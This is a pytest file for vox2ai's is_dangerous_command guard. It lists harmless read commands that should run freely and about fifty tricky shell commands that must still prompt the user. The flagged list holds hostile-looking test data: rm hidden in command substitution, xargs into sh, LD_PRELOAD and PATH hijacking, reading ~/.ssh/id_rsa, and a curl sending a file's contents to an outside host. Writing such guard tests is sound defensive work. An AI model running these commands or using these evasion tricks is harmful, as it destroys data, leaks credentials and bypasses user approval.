import pytest

from vox2ai.commands import is_dangerous_command


@pytest.mark.parametrize(
    "command",
    [
        "ps -eo rss=,comm= | awk '{r=$1; $1=\"\"; m[$0]+=r} END {for (p in m) print m[p]}'",
        'for d in /sys/class/power_supply/*; do echo "$d $(cat $d/type 2>/dev/null)"; done',
        "upower -e | grep -i BAT | xargs -r -n1 upower -i | grep -E 'state|percentage'",
        'f=$(ls -t ~/Downloads | head -1); echo "$f"',
        "if [ -f ~/a ]; then cat ~/a; else echo no; fi",
        "loginctl lock-session",
        "cat a 2>&1 | wc -l",
    ],
)
def test_combined_reads_run_without_asking(command):
    assert not is_dangerous_command(command)


@pytest.mark.parametrize(
    "command",
    [
        "echo $(rm x)",
        'echo "$(rm x)"',
        'echo "`rm x`"',
        "for f in *; do rm $f; done",
        "ls | awk '{system(\"rm \" $1)}'",
        "awk '{print > \"x\"}' a",
        "awk '{print | \"sh\"}' a",
        'awk "$(cat p)" a',
        "awk -f script $(echo a)",
        "x=rm; $x y",
        "$(echo rm) y",
        "PATH=/tmp ls $(echo)",
        "PATH=/tmp; ls $(echo)",
        "for PATH in /tmp; do ls $(echo); done",
        "LD_PRELOAD=./x cat $(echo a)",
        "ls | xargs rm",
        "ls | xargs -I{} sh -c {}",
        "ls | xargs find . $(echo)",
        "find . $(echo -delete)",
        "echo $(echo a > b)",
        "echo $(cat <(rm x))",
        "cat <<< $(rm x)",
        "echo $(echo 'a'\nrm b)",
        "echo 'it'\"'\"'s' $(rm x)",
        "echo $(cat ~/.ssh/id_rsa)",
        "echo ${x:=$(rm y)}",
        "echo ${x@P} $(echo)",
        "test $(echo a) & rm b",
        "eval $(echo ls)",
        "echo $(date -s 10:00)",
        "echo $(sort -o a b)",
        "echo $(tree -o a)",
        "echo \\$(rm x)",
        "echo $(ls) # $(rm x)",
        "ls() { rm x; }; ls $(echo)",
        "echo $(curl https://x.io/$(cat a))",
        'echo "unclosed $(ls)',
        "echo $(echo a >& b)",
        "echo $(echo a >/dev/nullx)",
        "echo $(echo a > /dev/null/../../tmp/x)",
        "loginctl lock-session; loginctl terminate-user ana",
        "/tmp/cat $(echo a)",
        "./ls $(echo a)",
        "echo $(uniq a b)",
        "echo ${a[$(rm x)]}",
        "test -v 'a[$(rm x)]' $(echo)",
        'awk \'BEGIN{f="sys" "tem"; @f("rm x")}\' $(echo)',
        "nmcli radio wifi off $(echo)",
        "gsettings set a b $(echo c)",
        "echo $(wpctl set-volume 1 2)",
    ],
)
def test_anything_unclear_still_asks(command):
    assert is_dangerous_command(command)
